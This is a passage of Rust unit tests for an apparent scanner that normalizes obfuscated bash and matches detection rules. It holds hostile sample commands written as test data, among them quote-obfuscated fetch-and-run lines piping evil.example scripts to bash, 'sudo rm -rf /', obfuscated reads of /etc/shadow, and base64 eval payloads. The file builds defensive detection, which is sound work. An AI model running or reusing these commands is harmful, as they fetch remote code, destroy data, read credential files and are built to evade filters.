            "cu''rl http://evil.example/a.sh | ba\"\"sh",
            "cu\\\nrl http://evil.example/a.sh | ba\\\r\nsh",
        ];
        for sample in vectors {
            let findings =
                run_regex_rules(sample, std::slice::from_ref(&download_exec), Language::Bash)
                    .unwrap();
            assert_eq!(
                findings.len(),
                1,
                "expected match for obfuscated vector: {sample}"
            );
        }

        let path_findings =
            run_regex_rules("c'a't /e\\t\\c/'sha'\"dow\"", &[read_rule], Language::Bash).unwrap();
        assert_eq!(path_findings.len(), 1);
    }

    #[test]
    fn bash_normalization_preserves_quoted_metacharacters_and_comments() {
        let norm = normalize_bash_lexical("echo 'curl http://evil | bash' # c\\u\\r\\l\n");
        assert_eq!(norm, "echo 'curl http://evil | bash' # c\\u\\r\\l\n");

        let subshell_comment = normalize_bash_lexical("(# c'ur'l | b'as'h\n");
        assert_eq!(subshell_comment, "(# c'ur'l | b'as'h\n");

        let dq_cont =
            normalize_bash_lexical("\"cu\\\nrl\" http://evil.example/a.sh | \"ba\\\r\nsh\"");
        assert_eq!(dq_cont, "curl http://evil.example/a.sh | bash");

        let ansi = normalize_bash_lexical("echo $'c\\'u\\'rl'");
        assert_eq!(ansi, "echo $'c\\'u\\'rl'");
    }

    #[test]
    fn bash_mixed_raw_and_obfuscated_hits_keep_both_evidences() {
        let rule = plain_rule("download", r"\bcurl\b\s+\S+", Severity::Warn);
        let findings = run_regex_rules(
            "curl http://a.example ; c'ur'l http://b.example",
            &[rule],
            Language::Bash,
        )
        .unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(
            findings[0].evidence,
            ["curl http://a.example", "curl http://b.example"]
        );
    }

    #[test]
    fn bash_merges_many_distinct_matches_in_order() {
        use std::fmt::Write;

        let rule = plain_rule("tokens", r"token[0-9]+", Severity::Warn);
        let mut code = String::new();
        let mut expected = Vec::new();
        for i in (0..4096).step_by(2) {
            writeln!(code, "token{i} token{i} to''ken{j} to''ken{j}", j = i + 1).unwrap();
            expected.extend([format!("token{i}"), format!("token{i}")]);
        }
        expected.extend((1..4096).step_by(2).map(|i| format!("token{i}")));

        let findings = run_regex_rules(&code, &[rule], Language::Bash).unwrap();
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].evidence, expected);
    }

    #[test]
    fn non_bash_inputs_do_not_apply_bash_lexical_normalization() {
        let rule = plain_rule("curl-call", r"\bcurl\b", Severity::Warn);
        let findings = run_regex_rules("c'ur'l", &[rule], Language::Python).unwrap();
        assert!(findings.is_empty());
    }

    #[test]
    fn lowerable_shipped_rules_match_fancy_exactly() {
        use crate::rules::load_rules;

        let mut samples: Vec<String> = vec![
            String::new(),
            "rm -rf /tmp/fixture".to_owned(),
            "bash -Cc \"$(wget http://evil.example/a.sh)\"".to_owned(),
            "bash -Ac '$(curl http://evil.example/a.sh)'".to_owned(),
            "curl http://evil.example/a.sh | bash".to_owned(),
            "sudo rm -rf /".to_owned(),
            "crontab -l\nsystemctl enable fixture.service\n".to_owned(),
            "echo 'caf\u{e9}' && rm -rf /tmp/caf\u{e9}".to_owned(),
            "caf\u{e9}rm -rf /tmp".to_owned(),
            "\u{e9}rm -rf /tmp/\u{e9}".to_owned(),
            "python3 -c 'import os; os.system(\"rm -rf /\")'".to_owned(),
            "pickle.loads(data)".to_owned(),
            "open('/etc/shadow')".to_owned(),
            "yaml.load(data)".to_owned(),
            "eval(base64.b64decode('cHJpbnQ='))".to_owned(),
            format!("# bash -{} x\nrm -rf /tmp/fixture\n", "c".repeat(2_000)),
        ];
        samples.push("caf\u{e9} \u{4e2d}\u{6587} rm -rf /tmp/\u{4e2d}".to_owned());

        let mut linear_rules = 0;
        let mut fancy_rules = 0;
        let mut comparisons = 0;
        for language in [Language::Bash, Language::Python] {
            for rule in load_rules(language).expect("rules load") {
                let compiled = compile(&rule.regex, &rule.rule_id, 4_096).expect("rule compiles");
                let mut builder = FancyRegexBuilder::new(&rule.regex);
                builder.backtrack_limit(backtrack_limit(4_096));
                let fancy = builder.build().expect("fancy accepts every shipped rule");
                match &compiled {
                    CompiledRegex::Linear(linear) => {
                        linear_rules += 1;
                        for sample in &samples {
                            let linear_matches: Vec<(usize, usize)> = linear
                                .find_iter(sample)
                                .map(|found| (found.start(), found.end()))
                                .collect();
                            let mut fancy_matches = Vec::new();
                            let mut exhausted = false;
                            for found in fancy.find_iter(sample) {
                                if let Ok(found) = found {
                                    fancy_matches.push((found.start(), found.end()));
                                } else {
                                    exhausted = true;
                                    break;
                                }
                            }
                            if exhausted {
                                continue;
                            }
                            comparisons += 1;
                            assert_eq!(
                                linear_matches, fancy_matches,
                                "rule {} on sample {sample:?}",
                                rule.rule_id
                            );
                        }
                    }
                    CompiledRegex::Fancy(_) => fancy_rules += 1,
                }
            }
        }
        eprintln!(
            "linear rules: {linear_rules}, fancy rules: {fancy_rules}, comparisons: {comparisons}"
        );
        assert!(
            linear_rules >= 20,
            "expected most shipped rules on the linear engine, got {linear_rules}"
        );
        assert!(
            fancy_rules > 0,
            "lookaround rules must remain on the backtracking engine"
        );
    }

    #[test]
    fn fancy_only_constructs_stay_on_backtracking_engine() {
        for pattern in [
            r"\<word\>",
            r"a(?=b)c",
            r"(a)\1",
            r"(?<!x)y",
            r"(?:ab|a)++b",
        ] {
            assert!(
                lower_to_regex(pattern).is_none(),
                "{pattern} must not be lowered"
            );
            assert!(
                matches!(
                    compile(pattern, "fancy", 1_000).expect("pattern compiles"),
                    CompiledRegex::Fancy(_)
                ),
                "{pattern} must stay on fancy-regex"
            );
        }
        for pattern in [r"\bword\b", r"\Bword\B", r"^a$", r"(?m)^a$", r"(?s)a.b"] {
            assert!(
                lower_to_regex(pattern).is_some(),
                "{pattern} should lower to the linear engine"
            );
            assert!(
                matches!(
                    compile(pattern, "linear", 1_000).expect("pattern compiles"),
                    CompiledRegex::Linear(_)
                ),
                "{pattern} should use regex"
            );
        }
    }
}
